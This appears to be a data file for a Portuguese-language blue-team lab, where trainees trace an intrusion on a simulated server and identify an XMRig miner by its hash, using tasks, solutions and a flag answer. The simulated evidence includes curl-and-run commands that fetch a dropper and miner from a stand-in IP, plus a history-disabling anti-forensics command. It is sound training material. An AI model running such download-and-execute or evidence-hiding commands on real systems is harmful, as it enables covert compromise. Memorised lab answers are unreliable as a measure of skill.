/* Cyber Visual — data/labs/iocs.js
   Blue team, lab 3: linha do tempo e indicadores de comprometimento (last, histórico, ls -lt, file, sha256sum, IOCs).
   Formato: ver data/labs/terminal.js. O arquivo de IOCs usa {{sha256:caminho}}: o terminal troca pelo hash real. */
window.LABS = window.LABS || [];
window.LABS.push({
  id: 'iocs', mod: 'blue', n: 3,
  title: 'Linha do tempo e IOCs',
  lede: 'A conta deploy, que a força bruta quebrou no lab de logs, foi usada às 8h. O invasor entrou por ela para instalar uma segunda cópia do minerador, longe da que você achou em /tmp no lab de processos. Monte a linha do tempo e confirme, pelo hash, que o arquivo é um malware conhecido.',
  min: 20, lvl: 'Intermediário',
  cmds: ['last', 'sudo cat', 'ls -lt', 'file', 'sha256sum', 'grep'],
  cfg: {
    user: 'ana', host: 'srv-web', sudo: true,
    users: { ana: { uid: 1000, groups: ['ana', 'adm', 'sudo'], home: '/home/ana' }, deploy: { uid: 1002, groups: ['deploy'], home: '/home/deploy' } },
    dirs: { '/dev/shm': { owner: 'root', mode: '1777' }, '/dev/shm/.s': { owner: 'deploy', mode: '755', mt: 'Dec  3 08:25' }, '/home/ana/intel': { owner: 'ana' } },
    files: {
      '/home/deploy/.bash_history': { c: 'w\nid\nsudo -l\ncd /dev/shm\nmkdir .s\ncd .s\ncurl -fsSL http://198.51.100.23/k.sh -o k.sh\nsh k.sh\nls -la\nset +o history\n', owner: 'deploy', mode: '600', mt: 'Dec  3 08:26' },
      '/etc/profile.d/historico.sh': '# Hardening: grava cada comando no ~/.bash_history assim que ele roda,\n# em vez de só quando a sessão termina.\nPROMPT_COMMAND="history -a"\n',
      '/dev/shm/.s/k.sh': { c: '#!/bin/sh\n# baixa e roda o minerador\ncd /dev/shm/.s && curl -fsSL http://198.51.100.23/update -o update && chmod +x update && ./update --donate-level 1 -o 198.51.100.23:4444 &\n', owner: 'deploy', mode: '644', mt: 'Dec  3 08:24' },
      '/dev/shm/.s/update': { c: 'ELF\nxmrig 6.21.0\nstratum+tcp://198.51.100.23:4444\n--donate-level\n', owner: 'deploy', mode: '755', size: 6918144, mt: 'Dec  3 08:25' },
      '/home/ana/intel/iocs-sha256.txt': { c: '# Indicadores de comprometimento (IOCs) do relatório de inteligência da semana\n# formato: hash SHA-256  família\n2f1c0a9e64d1b7c33e6f4b8d27a5c1e90f3b6a8d4c2e7f1a0b9d8c6e5f4a3b21  Mirai (botnet IoT)\n{{sha256:/dev/shm/.s/update}}  XMRig (minerador de criptomoeda)\n9b4e2d7a1c6f3e8b0d5a2c9f7e4b1d8a6c3f0e9b2d5a8c1f4e7b0a3d6c9f2e51  Cobalt Strike Beacon\n{{sha256:/dev/shm/.s/k.sh}}  Dropper do XMRig (script de instalação)\n', mt: 'Dec  3 07:00' },
      '/home/ana/intel/iocs-ip.txt': { c: '198.51.100.23\n203.0.113.45\n', mt: 'Dec  3 07:00' },
      '/var/log/auth.log': { c: 'Dec  3 03:40:12 srv-web sshd[5118]: Accepted publickey for sysadmin from 203.0.113.45 port 40812 ssh2: ED25519 SHA256:Wm3kT8xQ2vB7nL1pR5sY9cE4hJ6aZ0uF2gD8iK3oN7M\nDec  3 03:40:12 srv-web sshd[5118]: pam_unix(sshd:session): session opened for user sysadmin(uid=0) by (uid=0)\nDec  3 08:19:49 srv-web sshd[1271]: Accepted password for deploy from 203.0.113.45 port 52011 ssh2\nDec  3 08:19:49 srv-web sshd[1271]: pam_unix(sshd:session): session opened for user deploy(uid=1002) by (uid=0)\nDec  3 08:39:51 srv-web sshd[1271]: pam_unix(sshd:session): session closed for user deploy\n', owner: 'syslog', group: 'adm', mode: '640' }
    },
    last: 'ana      pts/0        10.0.50.12       Thu Dec  3 09:02   still logged in\ndeploy   pts/2        203.0.113.45     Thu Dec  3 08:19 - 08:39  (00:20)\nana      pts/0        10.0.50.12       Thu Dec  3 08:07 - 08:58  (00:51)\nsysadmin pts/1        203.0.113.45     Thu Dec  3 03:40   still logged in\nreboot   system boot  6.8.0-49-generic Thu Dec  3 01:12   still running\nbruno    pts/0        10.0.50.20       Wed Dec  2 17:11 - 18:04  (00:53)\n\nwtmp begins Mon Nov  2 00:00:01 2026'
  },
  tasks: [
    { t: 'Quando ele entrou', sol: 'last',
      d: 'Comece a linha do tempo pelo login. <code>last</code> mostra usuário, terminal, IP de origem, entrada, saída e duração. Anote quando a conta <b>deploy</b> entrou e saiu, e de onde.',
      hint: 'last',
      ok: c => c.ok && /^last\b/.test(c.line) },
    { t: 'O que ele digitou', sol: 'sudo cat /home/deploy/.bash_history',
      d: 'O bash guarda os comandos de cada usuário em <code>~/.bash_history</code>. O da deploy só abre com sudo: <code>sudo cat /home/deploy/.bash_history</code>. Repare no último comando: <code>set +o history</code> desliga o histórico, então o que ele fez depois não ficou registrado (<b>anti-forense</b>, como o famoso <code>unset HISTFILE</code>). Detalhe: por padrão o bash só grava o histórico quando a sessão termina, e esses truques apagariam a sessão inteira; este servidor grava cada comando na hora (veja <code>/etc/profile.d/historico.sh</code>).',
      hint: 'sudo cat /home/deploy/.bash_history',
      ok: c => c.ok && /^sudo (cat|less|tail|head)\b.*\/home\/deploy\/\.bash_history$/.test(c.line) },
    { t: 'Os arquivos e seus horários', sol: 'ls -lat /dev/shm/.s',
      d: 'Ele trabalhou numa pasta oculta dentro de <code>/dev/shm</code>, que fica na memória e some ao reiniciar. Liste com horários, do mais novo para o mais antigo: <code>ls -lat /dev/shm/.s</code> (<code>-t</code> ordena por data de modificação).',
      hint: 'ls -lat /dev/shm/.s',
      ok: c => c.ok && /^(sudo )?ls\b.*-\w*t.*\/dev\/shm\/\.s\/?$/.test(c.line) },
    { t: 'Que tipo de arquivo é', sol: 'file /dev/shm/.s/update',
      d: 'O nome “update” não diz nada. <code>file</code> olha o conteúdo e diz o tipo real: <code>file /dev/shm/.s/update</code>. Um executável <b>ELF</b> baixado da internet para uma pasta oculta é suspeito.',
      hint: 'file /dev/shm/.s/update',
      ok: c => c.ok && /^(sudo )?file\b.*\/dev\/shm\/\.s\/(update|\*)/.test(c.line) },
    { t: 'A impressão digital', sol: 'sha256sum /dev/shm/.s/update',
      d: 'Renomear um arquivo é fácil; mudar o <b>hash</b> sem mudar o conteúdo, não. Calcule o SHA-256: <code>sha256sum /dev/shm/.s/update</code>. Esse valor é um <b>IOC</b> (indicador de comprometimento) que dá para comparar com relatórios de ameaças. O outro lado: mudar um único byte gera um hash totalmente diferente, então o atacante troca de hash com facilidade; por isso IPs, caminhos e comportamento também entram na lista.',
      hint: 'sha256sum /dev/shm/.s/update',
      ok: c => c.ok && /^(sudo )?sha256sum\b.*\/dev\/shm\/\.s\/(update|\*)/.test(c.line) },
    { t: 'Comparar com os IOCs', sol: 'grep 8e18d9acd9c9601b /home/ana/intel/iocs-sha256.txt',
      d: 'O time de inteligência deixou uma lista em <code>~/intel/iocs-sha256.txt</code>. Procure o hash nela com <code>grep</code>: copie o hash (ou só o começo dele) e rode <code>grep COLE-AQUI ~/intel/iocs-sha256.txt</code>. A linha encontrada diz qual é o malware.',
      hint: 'grep seguido do hash (ou dos primeiros 12 caracteres) e do arquivo ~/intel/iocs-sha256.txt',
      /* precisa procurar pelo hash (ou parte dele), não pelo nome do malware */
      ok: c => { const n = c.sh.node('/dev/shm/.s/update'), h = n ? c.sh.constructor.sha256(n.c) : ''; const m = c.line.match(/[0-9a-f]{8,}/g) || []; return /iocs-sha256\.txt/.test(c.line) && /XMRig \(minerador/.test(c.out) && (m.some(x => h.includes(x)) || /^sha256sum\b.*\|\s*(awk|cut)\b.*grep\b.*-\w*f/.test(c.line)); } },
    { t: 'Enviar a flag', sol: 'submit CV{xmrig}', flag: true,
      d: 'Qual é a família do malware, segundo a lista de IOCs? Envie em minúsculas: <code>submit CV{familia}</code>.',
      hint: 'É o nome que aparece depois do hash na linha encontrada, em minúsculas.',
      ok: c => /^CV\{xmrig\}$/i.test(c.flag) }
  ],
  end: 'Sua linha do tempo: <b>08:19</b> login da deploy vindo de 203.0.113.45 (a senha quebrada por força bruta); <b>08:24</b> pasta oculta em /dev/shm e download do script; <b>08:25</b> o minerador XMRig chega e é executado; <b>08:26</b> o histórico é desligado; <b>08:39</b> fim da sessão. Enquanto isso, a conta sysadmin, do mesmo IP, continua conectada desde 03:40. O hash confirmou a família sem precisar rodar o arquivo. Esses IOCs (hash, IPs, caminho) vão para o SIEM e para o firewall, e a linha do tempo vai para o relatório do incidente.'
});
